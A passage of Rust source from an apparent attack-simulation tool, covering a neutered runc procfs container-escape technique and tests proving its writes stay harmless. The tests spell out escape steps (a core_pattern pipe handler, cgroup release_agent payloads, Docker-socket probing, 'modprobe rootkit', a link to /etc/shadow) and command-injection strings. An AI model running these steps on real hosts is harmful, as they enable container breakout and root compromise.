                info!("[DRY RUN] - Create symlinks targeting /proc paths");
                info!("[DRY RUN] - Probe procfs write accessibility");
                info!("[DRY RUN] - Attempt writes to writable /proc entries");
                info!("[DRY RUN] - Output directory: {}", output_dir);

                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: "DRY RUN: Would perform RunC Procfs Escape".to_string(),
                    artifacts: vec![output_dir],
                    cleanup_required: false,
                });
            }

            // Detect container environment
            let container_env = detect_container_environment_with_prefix("T1611.014");
            let caps = parse_capabilities_with_prefix("T1611.014");

            if !container_env.is_container && !force_mode {
                info!("[T1611.014] Not running in a container environment");
                findings.push(
                    "[INFO] Not detected as container - skipping (use force mode to override)"
                        .to_string(),
                );

                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: "[UNAVAILABLE] Not in a container environment - RunC escape not applicable (use --force to run anyway)".to_string(),
                    artifacts: vec![],
                    cleanup_required: false,
                });
            }

            if force_mode {
                info!("[T1611.014] [FORCE] Force mode enabled - bypassing namespace checks");
                findings.push(
                    "[FORCE] Force mode enabled - executing all procfs operations".to_string(),
                );
            }

            findings.push(format!(
                "[INFO] Container detected: {}",
                container_env.is_container
            ));
            findings.push(format!("[INFO] Runtime: {:?}", container_env.runtime));
            findings.push(format!(
                "[INFO] CAP_SYS_ADMIN: {}",
                has_capability(&caps, CAP_SYS_ADMIN)
            ));

            // Create directories
            let (output_dir, symlink_base) =
                private_output_dirs("[T1611.014]", &output_dir, &symlink_base)?;
            artefacts.push(output_dir.clone());
            artefacts.push(symlink_base.clone());
            let settings_before = kernel_settings();

            // =========================================================
            // Phase 1: Attempt shared mount manipulation
            // =========================================================
            info!("[T1611.014] Phase 1: Attempting shared mount manipulation");

            // Really changed, in a mount namespace that ends with mount: the
            // host's own propagation of / and /proc used to be changed, and
            // "restored" to private, which it had not been.
            let mut mounts_changed = 0;
            for args in [["--make-shared", "/proc"], ["--make-rslave", "/"]] {
                let line = args.join(" ");
                info!("[T1611.014] Executing: mount {}", line);
                match mount_in_own_namespace(&caps, &args).await {
                    Ok(output) if output.status.success() => {
                        mounts_changed += 1;
                        findings.push(format!(
                            "[EXEC] mount {line} SUCCEEDED (in a mount namespace of its own, gone again)"
                        ));
                    }
                    Ok(output) => findings.push(format!(
                        "[INFO] mount {line} blocked: {}",
                        String::from_utf8_lossy(&output.stderr).trim()
                    )),
                    Err(e) => findings.push(format!("[ERROR] mount {line} error: {}", e)),
                }
            }

            // Check current mount propagation
            info!("[T1611.014] Checking mount propagation types");
            let findmnt_output = Command::new("findmnt")
                .args(["-o", "TARGET,PROPAGATION", "/proc"])
                .output()
                .await;

            if let Ok(output) = findmnt_output {
                if output.status.success() {
                    let info = String::from_utf8_lossy(&output.stdout);
                    findings.push(format!("[INFO] /proc mount propagation: {}", info.trim()));
                }
            }

            // =========================================================
            // Phase 2: Create symlinks targeting /proc paths
            // =========================================================
            info!("[T1611.014] Phase 2: Creating symlinks to /proc targets");

            for (idx, target) in procfs_targets.iter().enumerate() {
                let symlink_path = format!("{}/procfs_target_{}", symlink_base, idx);

                debug!(
                    "[T1611.014] Creating symlink: {} -> {}",
                    symlink_path, target
                );

                let _ = fs::remove_file(&symlink_path);

                match std::os::unix::fs::symlink(target, &symlink_path) {
                    Ok(_) => {
                        info!(
                            "[T1611.014] [OK] Created symlink: {} -> {}",
                            symlink_path, target
                        );
                        findings.push(format!(
                            "[EXEC] Symlink created: {} -> {}",
                            symlink_path, target
                        ));
                        created_symlinks.push(symlink_path.clone());
                        artefacts.push(symlink_path);
                    }
                    Err(e) => {
                        findings.push(format!(
                            "[ERROR] Failed to create symlink to {}: {}",
                            target, e
                        ));
                    }
                }
            }

            // =========================================================
            // Phase 3: Probe procfs write accessibility
            // =========================================================
            info!("[T1611.014] Phase 3: Probing procfs write accessibility");

            let mut writable_paths = Vec::new();

            for target in &procfs_targets {
                debug!("[T1611.014] Probing: {}", target);

                // Check readability
                match fs::read_to_string(target) {
                    Ok(content) => {
                        let preview = content.chars().take(50).collect::<String>();
                        findings.push(format!("[EXEC] Readable: {} = {}", target, preview.trim()));
                    }
                    Err(e) => {
                        findings.push(format!("[INFO] Not readable: {} - {}", target, e));
                    }
                }

                // Check write access via test
                let write_test = Command::new("test").args(["-w", target]).output().await;

                if let Ok(output) = write_test {
                    if output.status.success() {
                        findings.push(format!("[EXEC] Writable: {}", target));
                        info!("[T1611.014] [OK] Writable: {}", target);
                        writable_paths.push(target.to_string());
                    }
                }
            }

            // =========================================================
            // Phase 4: Attempt writes to writable /proc entries
            // =========================================================
            info!("[T1611.014] Phase 4: Attempting writes to /proc entries");

            // The hostname is per UTS namespace: written for real in one made
            // for it.  Without CAP_SYS_ADMIN there is none to be had.
            let hostname = "/proc/sys/kernel/hostname";
            if has_capability(&caps, CAP_SYS_ADMIN) {
                info!("[T1611.014] Attempting write to {hostname}");
                let line = format!("echo 'signalbench-test' > {hostname}");
                findings.push(
                    match Command::new("unshare").args(["--uts", "sh", "-c", &line]).output().await {
                        Ok(o) if o.status.success() => {
                            info!("[T1611.014] [OK] hostname write succeeded!");
                            "[OK] Write to hostname SUCCEEDED - escape possible! (in a UTS namespace of its own)".to_string()
                        }
                        Ok(o) => format!(
                            "[INFO] hostname write blocked: {}",
                            String::from_utf8_lossy(&o.stderr).trim()
                        ),
                        Err(e) => format!("[ERROR] hostname write error: {e}"),
                    },
                );
            } else {
                findings.push(attempt_setting_write("[T1611.014]", "signalbench-test", hostname).await);
            }

            // core_pattern and panic are the whole kernel's: opened, not written
            for (value, setting) in [
                ("|/tmp/core_handler", "/proc/sys/kernel/core_pattern"),
                ("1", "/proc/sys/kernel/panic"),
            ] {
                findings.push(attempt_setting_write("[T1611.014]", value, setting).await);
            }
            findings.push(settings_finding(&settings_before));

            // Enumerate writable sysctl entries
            info!("[T1611.014] Enumerating accessible sysctl entries");
            let sysctl_output = Command::new("sysctl").args(["-a"]).output().await;

            if let Ok(output) = sysctl_output {
                if output.status.success() {
                    let sysctl_count = String::from_utf8_lossy(&output.stdout).lines().count();
                    findings.push(format!(
                        "[INFO] sysctl -a returned {} entries",
                        sysctl_count
                    ));

                    // Save sysctl output
                    let sysctl_file = format!("{}/sysctl_entries.txt", output_dir);
                    if let Ok(mut f) = private_file(&sysctl_file) {
                        let _ = f.write_all(&output.stdout);
                        artefacts.push(sysctl_file);
                    }
                }
            }

            // Write report
            let report_file = format!("{}/procfs_escape_report.txt", output_dir);
            if let Ok(mut f) = private_file(&report_file) {
                let report = format!(
                    "SignalBench T1611.014 - RunC Procfs Escape Report\n{}\n\nCVE: CVE-2025-52881\n\nSymlinks Created: {}\nWritable Paths Found: {}\nMount Modifications (in their own namespace): {}\n\nFindings:\n{}\n",
                    "=".repeat(60),
                    created_symlinks.len(),
                    writable_paths.len(),
                    mounts_changed,
                    findings.join("\n")
                );
                let _ = f.write_all(report.as_bytes());
                artefacts.push(report_file);
            }

            let message = runc_verdict("CVE-2025-52881", container_env.is_container, &findings, "Procfs paths");

            let message = format!("{message} (core_pattern and panic opened for writing, never written; hostname and mount changes in namespaces of their own)");

            info!("[T1611.014] Technique complete: {}", message);

            Ok(SimulationResult {
                technique_id: self.info().id,
                success: true,
                message,
                artifacts: artefacts,
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artefacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            debug!("[T1611.014] Starting cleanup");
            // The mounts and settings were only ever changed in namespaces that
            // are gone: what is left is the run's two directories.
            remove_artifacts(artefacts)
                .map_err(|e| format!("[T1611.014] Cleanup incomplete: {e}"))?;

            info!("[T1611.014] Cleanup complete");
            Ok(())
        })
    }
}

#[cfg(test)]
mod val110_tests {
    use super::*;
    use crate::techniques::validation::{evidence::State, result_state};
    use std::os::unix::fs::{symlink, PermissionsExt};

    /// S6: --force and ALL_CAPS wrote /tmp/modprobe_test into kernel.modprobe
    /// and |/tmp/core_handler into core_pattern, and nothing put them back.
    /// The attempt opens the setting and the value goes elsewhere.
    #[tokio::test]
    async fn a_setting_write_opens_the_setting_and_writes_nothing() {
        let d = tempfile::tempdir().unwrap();
        // a pipe nobody can truncate stands in for the setting: what reaches
        // it can be read, and that it was opened for writing shows as EOF
        let setting = d.path().join("core_pattern");
        let name = std::ffi::CString::new(setting.to_str().unwrap()).unwrap();
        assert_eq!(unsafe { libc::mkfifo(name.as_ptr(), 0o600) }, 0);
        let reader = {
            let setting = setting.clone();
            std::thread::spawn(move || fs::read(setting).unwrap())
        };
        let finding =
            attempt_setting_write("[t]", "|/tmp/core_handler", setting.to_str().unwrap()).await;
        assert!(finding.starts_with("[OK] core_pattern opened for writing"), "{finding}");
        assert_eq!(reader.join().unwrap(), b"", "the value must not reach the setting");
        // the command line still reads as the attack does
        let line = harmless_setting_write("|/tmp/core_handler", "/proc/sys/kernel/core_pattern");
        assert!(line.starts_with("echo '|/tmp/core_handler' > /proc/sys/kernel/core_pattern "), "{line}");
        let finding = attempt_setting_write("[t]", "1", "/nonexistent/panic").await;
        assert!(finding.starts_with("[INFO] Write to panic blocked"), "{finding}");
    }

    /// S6, for the whole file: no technique writes a kernel setting, and no
    /// mount or propagation change is made outside a namespace of its own.
    #[test]
    fn no_escape_technique_writes_a_kernel_setting_for_real() {
        let source = include_str!("container_escape.rs");
        let code = &source[..source.find("mod val110_tests").unwrap()];
        for line in code.lines().map(str::trim).filter(|l| !l.starts_with("//")) {
            assert!(!line.contains("> /proc/sys"), "{line}");
            assert!(!line.contains("\"--make-private\""), "{line}");
            if line.contains("--make-shared\"") || line.contains("\"--make-rslave") {
                assert!(line.starts_with("for args in"), "through mount_in_own_namespace: {line}");
            }
        }
        for setting in ["core_pattern", "modprobe", "panic"] {
            let direct = format!("fs::write(\"/proc/sys/kernel/{setting}\"");
            assert!(!code.contains(&direct), "{direct}");
        }
        let run = settings_finding(&kernel_settings());
        assert!(run.starts_with("[SAFE] Verified"), "{run}");
    }

    /// S12: `chmod u+s <mount>/signalbench_suid_shared_test` as root, by path,
    /// in a directory another user can write to.
    #[test]
    fn suid_tests_are_not_made_where_another_user_could_swap_the_file() {
        let d = tempfile::tempdir().unwrap();
        let mount = d.path().join("shared");
        fs::create_dir(&mount).unwrap();
        fs::set_permissions(&mount, fs::Permissions::from_mode(0o755)).unwrap();
        shared_suid_target(mount.to_str().unwrap()).unwrap();
        for open in [0o777, 0o775, 0o1777] {
            fs::set_permissions(&mount, fs::Permissions::from_mode(open)).unwrap();
            assert!(shared_suid_target(mount.to_str().unwrap()).is_err(), "{open:o}");
        }
        assert!(shared_suid_target("/nonexistent/mount").is_err());
        // the check stands before the file and the chmods
        let source = include_str!("container_escape.rs");
        let run = &source[source.find("impl AttackTechnique for SuidPrivilegeEscape").unwrap()..];
        let check = run.find("shared_suid_target(&mount.target)").unwrap();
        assert!(check < run.find("write_private(&test_path").unwrap());
        assert!(check < run.find(".args([\"u+s\", &test_path])").unwrap());
    }

    /// In a container release_agent named a path in the host's /tmp that any
    /// user of the host could make before the kernel, as root, ran it.
    #[test]
    fn a_containers_release_agent_names_nothing_a_host_user_can_make() {
        let payload = "/tmp/signalbench_cgroup_escape_x/cgroup_escape_payload.sh";
        assert_eq!(release_agent_target(true, payload), payload);
        let agent = release_agent_target(false, payload);
        assert_eq!(Path::new(agent).parent(), Some(Path::new("/")), "{agent}");
        assert!(!kernel_runs_ours(true, payload));
    }

    /// v1.10 rc 2, CE-6: `docker pull alpine:latest` moved the name off the
    /// image the host had, for good.
    #[tokio::test]
    async fn an_image_name_the_pull_moved_is_put_back() {
        let d = tempfile::tempdir().unwrap();
        // tags/<name> holds the ID; images/<id> is there while the image is
        let script = d.path().join("docker");
        fs::write(
            &script,
            format!(
                "cd '{}'; echo \"$*\" >> log\n\
                 case \"$1\" in\n\
                 images) cat \"tags/$4\" 2>/dev/null; exit 0;;\n\
                 tag) [ -e \"images/$2\" ] && echo \"$2\" > \"tags/$3\";;\n\
                 image) grep -lx \"$5\" tags/* | wc -l;;\n\
                 rmi) rm \"images/$2\";;\n\
                 esac\n",
                d.path().display()
            ),
        )
        .unwrap();
        let docker = ["sh", script.to_str().unwrap()];
        for dir in ["tags", "images"] {
            fs::create_dir(d.path().join(dir)).unwrap();
        }
        let tag = |name: &str, id: &str| fs::write(d.path().join("tags").join(name), format!("{id}\n")).unwrap();
        let image = |id: &str| d.path().join("images").join(id);
        let named = || fs::read_to_string(d.path().join("tags/alpine:latest")).unwrap();
        for id in ["old", "new"] {
            fs::write(image(id), b"").unwrap();
        }
        tag("alpine:latest", "new"); // after the pull
        restore_image_tag(&docker, "alpine:latest", "old").await.unwrap();
        assert_eq!(named(), "old\n");
        assert!(!image("new").exists() && image("old").exists());
        // nothing moved: nothing done
        fs::remove_file(d.path().join("log")).unwrap();
        restore_image_tag(&docker, "alpine:latest", "old").await.unwrap();
        assert_eq!(fs::read_to_string(d.path().join("log")).unwrap(), "images -q --no-trunc alpine:latest\n");
        // the newer one had a name of its own before the run: it stays
        fs::write(image("new"), b"").unwrap();
        tag("alpine:3.22", "new");
        tag("alpine:latest", "new");
        restore_image_tag(&docker, "alpine:latest", "old").await.unwrap();
        assert!(named() == "old\n" && image("new").exists());
        // the old one is gone: said, not passed over
        tag("alpine:latest", "new");
        let e = restore_image_tag(&docker, "alpine:latest", "gone").await.unwrap_err();
        assert!(e.contains("was gone before"), "{e}");
        // and the run lists it before the pull
        let source = include_str!("container_escape.rs");
        let listed = source.find("docker_image_was:alpine:latest={id}").unwrap();
        assert!(listed < source.find(".args([\"pull\", \"alpine:latest\"])").unwrap());
    }

    /// v1.10 rc 2, CE-7: in a chroot the namespaces are the host's and the
    /// path is not: the kernel ran what stood there in the real /tmp.
    #[test]
    fn a_payload_is_only_ours_when_the_kernels_root_has_the_same_file() {
        let d = tempfile::tempdir().unwrap();
        let payload = d.path().join("payload.sh");
        fs::write(&payload, b"ours").unwrap();
        let path = payload.to_str().unwrap();
        assert!(same_file_from(Path::new("/"), path));
        // a root where somebody made the same path, and one without it
        let root = d.path().join("root");
        assert!(!same_file_from(&root, path));
        let theirs = root.join(path.trim_start_matches('/'));
        fs::create_dir_all(theirs.parent().unwrap()).unwrap();
        fs::write(&theirs, b"theirs").unwrap();
        assert!(!same_file_from(&root, path));
        assert!(!kernel_runs_ours(false, "/nonexistent/payload.sh"));
    }

    /// v1.10 rc 2, CE-1: `cat`, `sh`, `id` and `rm` in another root were
    /// looked up through a PATH nobody had checked there.
    #[test]
    fn commands_in_another_root_are_never_found_in_usr_local() {
        for dir in OTHER_ROOT_PATH.split(':') {
            assert!(["/usr/sbin", "/usr/bin", "/sbin", "/bin"].contains(&dir), "{dir}");
        }
        let source = include_str!("container_escape.rs");
        let code = &source[..source.find("mod val110_tests").unwrap()];
        let mut sites = 0;
        for program in ["nsenter", "chroot"] {
            assert!(enters_another_root(program));
            for (at, call) in code.match_indices(&format!("Command::new(\"{program}\")")) {
                let set = code[at + call.len()..].trim_start().starts_with(".env(\"PATH\", OTHER_ROOT_PATH)");
                // into PID 1's pid namespace only: the root stays ours
                let own_root = code[at..].starts_with(
                    "Command::new(\"nsenter\")\n                    .args([\"--target\", \"1\", \"--pid\", \"--\", \"ps\", \"aux\"])",
                );
                assert!(set || own_root, "{}", &code[at..at + 160]);
                sites += 1;
            }
        }
        assert!(sites >= 9, "{sites}");
        let docker = &code[code.find("Executing: docker run with chroot /host").unwrap()..];
        let docker = &docker[..docker.find(".limit(DOCKER_LIMIT)").unwrap()];
        let path = docker.find("PATH={OTHER_ROOT_PATH}").expect("docker run -e PATH");
        assert!(path < docker.find("\"chroot\"").unwrap());
        assert!(!enters_another_root("docker"));
    }

    /// ... and /usr/sbin and /sbin, which it holds now, are checked too.
    #[test]
    fn every_directory_of_the_other_roots_path_is_checked() {
        for part in OTHER_ROOT_PATH.split(':').map(|p| p.trim_start_matches('/')) {
            let d = tempfile::tempdir().unwrap();
            let root = d.path().join("host");
            for p in ["", "usr", part] {
                fs::create_dir_all(root.join(p)).unwrap();
                fs::set_permissions(root.join(p), fs::Permissions::from_mode(0o755)).unwrap();
            }
            trusted_root(root.to_str().unwrap()).unwrap();
            fs::set_permissions(root.join(part), fs::Permissions::from_mode(0o775)).unwrap();
            assert!(trusted_root(root.to_str().unwrap()).is_err(), "{part}");
        }
    }

    /// ACC-1's class: T1611-CVE ran /usr/local/bin/runc by its path, past the
    /// check of PATH.
    #[test]
    fn a_runc_another_user_can_change_is_never_run() {
        let d = tempfile::tempdir().unwrap();
        let runc = d.path().join("runc");
        fs::write(&runc, b"").unwrap();
        for (mode, ok) in [(0o755, true), (0o777, false)] {
            fs::set_permissions(&runc, fs::Permissions::from_mode(mode)).unwrap();
            assert_eq!(trusted_program(&runc).is_ok(), ok, "file {mode:o}");
            fs::set_permissions(&runc, fs::Permissions::from_mode(0o755)).unwrap();
            fs::set_permissions(d.path(), fs::Permissions::from_mode(mode)).unwrap();
            assert_eq!(trusted_program(&runc).is_ok(), ok, "directory {mode:o}");
            fs::set_permissions(d.path(), fs::Permissions::from_mode(0o755)).unwrap();
        }
        let source = include_str!("container_escape.rs");
        let checked = source.find("trusted_program(Path::new(runc_path))").unwrap();
        assert!(checked < source.find("Command::new(runc_path)").unwrap());
    }

    /// v1.10 rc 2, CE-3: runc 1.1.12 was "vulnerable" for its "spec: 1.0.2-dev".
    #[test]
    fn a_patched_runc_is_not_called_vulnerable() {
        let of = |v: &str| {
            runc_cve_2019_5736(&format!("runc version {v}\ncommit: v1.1.12-0-g51d5e946\nspec: 1.0.2-dev\ngo: go1.20.13\n"))
        };
        for patched in ["1.1.12", "1.0.0-rc6", "1.0.0-rc10+dev", "1.0.0-rc.93", "1.0.0", "1.0.0~rc93+ds1", "1.3.0"] {
            assert_eq!(of(patched), Some(false), "{patched}");
        }
        for old in ["1.0.0-rc5", "1.0.0-rc5+dev", "1.0.0-rc2", "0.1.1", "0.1.1+dfsg1"] {
            assert_eq!(of(old), Some(true), "{old}");
        }
        for none in ["", "crun version 1.8.1\n", "runc version spec: 1.0.0\n"] {
            assert_eq!(runc_cve_2019_5736(none), None, "{none}");
        }
    }

    /// ... and every 5.8 to 5.15 kernel had Dirty Pipe, fixed or not.
    #[test]
    fn a_kernel_is_judged_by_its_patch_level_and_a_distributions_is_not_judged() {
        use KernelCve::{CannotTell, NotAffected, Vulnerable};
        for (release, pipe, cow) in [
            ("5.15.24", Vulnerable, NotAffected),
            ("5.15.25", NotAffected, NotAffected),
            ("5.15.150", NotAffected, NotAffected),
            ("5.10.101", Vulnerable, NotAffected),
            ("5.10.102", NotAffected, NotAffected),
            ("5.16.10", Vulnerable, NotAffected),
            ("5.16.11", NotAffected, NotAffected),
            ("5.13.19", Vulnerable, NotAffected),
            ("5.15.0-91-generic", CannotTell, NotAffected),
            ("5.14.0-362.8.1.el9_3.x86_64", CannotTell, NotAffected),
            ("5.10.0-28-amd64", CannotTell, NotAffected),
            ("5.7.19", NotAffected, NotAffected),
            ("6.8.0", NotAffected, NotAffected),
            ("6.8.0-45-generic", NotAffected, NotAffected),
            ("4.8.2", NotAffected, Vulnerable),
            ("4.8.3", NotAffected, NotAffected),
            ("4.4.0-210-generic", NotAffected, CannotTell),
            ("3.10.0-1160.el7.x86_64", NotAffected, CannotTell),
            ("4.19.0-26-amd64", NotAffected, NotAffected),
        ] {
            assert_eq!(kernel_cves(release), Some((pipe, cow)), "{release}");
        }
        assert_eq!(kernel_cves("unknown"), None);
    }

    /// v1.10 rc 2, CE-4: a line of /proc/self/mountinfo cut at byte 100, in
    /// the middle of a character of a mount point any user can choose.
    #[test]
    fn a_mountinfo_line_is_never_cut_through_a_character() {
        for pad in 0..2 {
            let line = format!("99 1 0:50 / /home/bob/overlay{}{} rw - fuse x rw", "x".repeat(pad), "\u{e9}".repeat(60));
            assert!(line.len() > 100);
            assert!(head(&line, 100).contains("overlay"));
        }
        let source = include_str!("container_escape.rs");
        let code = &source[..source.find("mod val110_tests").unwrap()];
        let cut = regex::Regex::new(r"&\w+\[\.\.\d+\]").unwrap();
        assert!(cut.find(code).is_none(), "{:?}", cut.find(code));
    }

    /// v1.10 rc 2, CE-8: output_dir and socket_path went into bash -c lines
    /// unquoted.
    #[tokio::test]
    async fn a_parameter_is_one_word_of_a_shell_line() {
        let d = tempfile::tempdir().unwrap();
        let dir = d.path().join("Red Team; touch pwned; $(id)");
        fs::create_dir(&dir).unwrap();
        let file = dir.join("cgroup.procs");
        let path = file.to_str().unwrap();
        let bash = |line: String| async move {
            let out = Command::new("bash").args(["-c", &line]).current_dir(d.path()).output().await.unwrap();
            assert!(out.status.success(), "{line}: {out:?}");
            assert_eq!(fs::read_dir(d.path()).unwrap().count(), 1, "{line}");
            fs::read_to_string(path).unwrap()
        };
        assert_eq!(bash(echo_line("1", path)).await, "1\n");
        // (a fresh file for the second line)
        assert_eq!(echo_line("/tmp/x/payload.sh", "/tmp/x/release_agent"), "echo /tmp/x/payload.sh > /tmp/x/release_agent");
        assert_eq!(
            trigger_line("/tmp/x/cgroup.procs"),
            "sh -c 'echo $$ > /tmp/x/cgroup.procs && exit 0' 2>/dev/null || true",
            "the line is what it was"
        );
        assert_eq!(
            socat_line("/var/run/docker.sock").unwrap(),
            "echo -e 'GET /version HTTP/1.0\\r\\n\\r\\n' | socat - UNIX-CONNECT:/var/run/docker.sock 2>/dev/null | head -20"
        );
        assert!(socat_line("/run/my docker.sock").unwrap().contains("'UNIX-CONNECT:/run/my docker.sock'"));
        for more in ["x; id; #", "x!!EXEC:id", "x,fork", "$(id)", ""] {
            assert_eq!(socat_line(more), None, "{more}");
        }
    }

    #[tokio::test]
    async fn the_trigger_reaches_a_cgroup_whose_path_has_spaces() {
        let d = tempfile::tempdir().unwrap();
        let dir = d.path().join("Red Team; touch pwned");
        fs::create_dir(&dir).unwrap();
        let procs = dir.join("cgroup.procs");
        let line = trigger_line(procs.to_str().unwrap());
        let out = Command::new("bash").args(["-c", &line]).current_dir(d.path()).output().await.unwrap();
        assert!(out.status.success(), "{out:?}");
        assert!(fs::read_to_string(&procs).unwrap().trim().parse::<u32>().is_ok());
        assert_eq!(fs::read_dir(d.path()).unwrap().count(), 1);
    }

    /// v1.10 rc 2, CE-9: the verdict counted a tag nothing pushed, and
    /// "writable" was read off the mode of a file on a read-only mount.
    #[test]
    fn a_setting_that_can_be_written_is_an_escape_vector() {
        let f = |tags: &[&str]| tags.iter().map(|t| t.to_string()).collect::<Vec<_>>();
        let none = f(&["[INFO] core_pattern permissions: 644 (writable: false)", "[WARNING] core_pattern uses userspace handler"]);
        assert!(breakout_verdict(&none).contains("No direct escape vectors"));
        let two = f(&["[VULN] core_pattern is writable", "[INFO] x", "[VULN] kernel.modprobe is writable"]);
        assert!(breakout_verdict(&two).contains("2 escape vectors detected"), "{}", breakout_verdict(&two));
        let d = tempfile::tempdir().unwrap();
        let file = d.path().join("setting");
        fs::write(&file, b"core").unwrap();
        assert!(can_write(file.to_str().unwrap()));
        assert!(!can_write("/nonexistent/setting"));
        if unsafe { libc::geteuid() } != 0 {
            // mode 0644, root's: the mode bits said yes
            assert!(!can_write("/proc/sys/kernel/core_pattern"));
        }
    }

    /// v1.10 rc 2, CE-10: the links the run makes in its own directory were
    /// "successful operations - potential escape vectors found".
    #[test]
    fn what_a_runc_escape_prepares_is_not_an_escape() {
        let f = |tags: &[&str]| tags.iter().map(|t| t.to_string()).collect::<Vec<_>>();
        let prepared = f(&["[EXEC] Symlink created: a -> b", "[EXEC] stat succeeded: x", "[INFO] Write to core_pattern blocked: x"]);
        assert_eq!(
            runc_verdict("CVE-2025-31133", true, &prepared, "Masked paths"),
            "CVE-2025-31133: Masked paths appear protected"
        );
        let mut open = prepared.clone();
        open.push("[OK] core_pattern opened for writing - escape possible!".to_string());
        let v = runc_verdict("CVE-2025-31133", true, &open, "Masked paths");
        assert!(v.starts_with("CVE-2025-31133: 1 protection(s) did not hold"), "{v}");
        let host = runc_verdict("CVE-2025-31133", false, &open, "Masked paths");
        assert!(host.starts_with("Host, not a container: escape verdict not applicable"), "{host}");
        // [OK] in the three techniques is only what the verdict may count
        let source = include_str!("container_escape.rs");
        let runs = &source[source.find("impl AttackTechnique for RunCMaskedPathEscape").unwrap()
            ..source.find("mod val110_tests").unwrap()];
        for line in runs.lines().filter(|l| l.contains("\"[OK]")) {
            assert!(
                ["let shown = if onto.starts_with(\"/proc/\")", "Console bind mount", "Write to hostname"]
                    .iter()
                    .any(|counted| line.contains(counted)),
                "{line}"
            );
        }
    }

    /// v1.10 rc 2, CE-11: `modprobe rootkit` loads the module of that name on
    /// a machine that has one.
    #[tokio::test]
    async fn a_module_that_exists_is_never_loaded() {
        let d = tempfile::tempdir().unwrap();
        let (script, log) = (d.path().join("modprobe"), d.path().join("log"));
        fs::write(
            &script,
            format!(
                "echo \"$*\" >> '{}'\ncase \"$*\" in *rootkit) [ -e '{}' ] && exit 0;; esac\n\
                 echo \"modprobe: FATAL: Module $1 not found\" >&2; exit 1\n",
                log.display(),
                d.path().join("installed").display()
            ),
        )
        .unwrap();
        let modprobe = ["sh", script.to_str().unwrap()];
        let finding = load_missing_module(&modprobe, "rootkit").await;
        assert_eq!(finding, "[EXEC] modprobe rootkit - FAILED (module not found - expected)");
        assert_eq!(fs::read_to_string(&log).unwrap(), "--show-depends rootkit\nrootkit\n");
        fs::write(d.path().join("installed"), b"").unwrap();
        fs::write(&log, b"").unwrap();
        let finding = load_missing_module(&modprobe, "rootkit").await;
        assert!(finding.starts_with("[SAFE] modprobe rootkit - not run"), "{finding}");
        assert_eq!(fs::read_to_string(&log).unwrap(), "--show-depends rootkit\n");
        let info = KernelModuleEscape {}.info().description;
        for name in FAKE_MODULES {
            assert!(info.contains(name), "{name}: {info}");
        }
    }

    /// v1.10 rc 2, CE-12: on a plain host T1611-PIDNS and -PRIV logged
    /// "[CRITICAL] Host filesystem access VERIFIED".
    #[test]
    fn only_an_escape_is_critical() {
        let seen = VerificationResult { verified: true, evidence: "PID 1 comm='systemd'".to_string() };
        assert_eq!(verification_lines("T1611-PIDNS", &seen, None), ["[T1611-PIDNS] [VERIFIED] PID 1 comm='systemd'"]);
        assert_eq!(
            verification_lines("T1611-PIDNS", &seen, Some("Host PID namespace access"))[1],
            "[T1611-PIDNS] [CRITICAL] Host PID namespace access VERIFIED: PID 1 comm='systemd'"
        );
        let not = VerificationResult { verified: false, evidence: "x".to_string() };
        assert_eq!(verification_lines("T", &not, Some("y")), ["[T] [UNVERIFIED] x"]);
        let in_container = detect_container_environment_with_prefix("test").is_container;
        assert_eq!(if_escaped("test", "x").is_some(), in_container);
        let source = include_str!("container_escape.rs");
        for (technique, check) in [("T1611-PIDNS", "pidns_result"), ("T1611-PRIV", "comm_check")] {
            let call = format!("\"{technique}\",\n");
            let at = source
                .match_indices("log_verification(")
                .map(|(at, _)| &source[at..at + 260])
                .find(|c| c.contains(&call) && c.contains(check))
                .unwrap();
            assert!(at.contains("if_escaped("), "{at}");
        }
    }

    /// A v1 hierarchy the host uses had its release_agent cleared.
    #[tokio::test]
    async fn a_release_agent_is_put_back_and_cleanup_says_when_it_is_not() {
        let d = tempfile::tempdir().unwrap();
        let agent = d.path().join("release_agent");
        let path = agent.to_str().unwrap();
        for before in ["/lib/systemd/systemd-cgroups-agent\n", "\n", ""] {
            fs::write(&agent, "/tmp/x/cgroup_escape_payload.sh\n").unwrap();
            restore_release_agent(path, before).unwrap();
            assert_eq!(fs::read_to_string(&agent).unwrap().trim_end(), before.trim_end());
        }
        let e = restore_release_agent("/nonexistent/release_agent", "x").unwrap_err();
        let e = CgroupReleaseAgentEscape {}
            .cleanup(&[format!("not_undone:{e}")])
            .await
            .unwrap_err();
        assert!(e.contains("release_agent not restored to 'x'"), "{e}");
    }

    /// `touch /tmp/signalbench_mount_test` as root followed a planted link:
    /// one to /etc/nologin locks every user out.
    #[tokio::test]
    async fn a_touch_test_never_follows_a_planted_link_and_leaves_nothing() {
        let d = tempfile::tempdir().unwrap();
        let path = d.path().join("signalbench_mount_test");
        let (writable, finding) = touch_test(path.to_str().unwrap()).await;
        assert!(writable && finding.contains("SUCCESS"), "{finding}");
        assert!(fs::symlink_metadata(&path).is_err());
        let target = d.path().join("nologin");
        symlink(&target, &path).unwrap();
        let (writable, finding) = touch_test(path.to_str().unwrap()).await;
        assert!(!writable && finding.contains("not run"), "{finding}");
        assert!(!target.exists());
        assert!(fs::symlink_metadata(&path).unwrap().file_type().is_symlink(), "not ours to remove");
        let (writable, _) = touch_test("/proc/signalbench_mount_test").await;
        assert!(!writable);
        // /var/log on Ubuntu is a group's: the file can be swapped for a link
        // before touch opens it (rc 2, CE-5)
        let source = include_str!("container_escape.rs");
        let run = &source[source.find("async fn touch_test").unwrap()..];
        let run = &run[..run.find("\nasync fn").unwrap()];
        assert!(run.contains("made.is_ok() { &[\"-h\", \"-c\"] }") && run.contains(".args(flags)"));
        let out = Command::new("touch").args(["-h", "-c"]).arg(&path).output().await.unwrap();
        assert!(out.status.success() && !target.exists(), "{out:?}");
    }

    /// The run put a link to / and one to /etc/shadow in /var/log until
    /// cleanup, for every root reader of that directory to follow.
    #[tokio::test]
    async fn the_log_symlink_attack_never_makes_a_link() {
        let d = tempfile::tempdir().unwrap();
        let link = d.path().join("signalbench_k8s_shadow");
        let finding = attempt_symlink("/etc/shadow", link.to_str().unwrap()).await;
        assert!(finding.starts_with("[ATTEMPT] ln -s /etc/shadow"), "{finding}");
        // a directory put in the file's place is a taken name too (rc 2, CE-5)
        let taken = d.path().join("taken");
        fs::create_dir(&taken).unwrap();
        let args = ["-s", "-T", "/etc/shadow", taken.to_str().unwrap()];
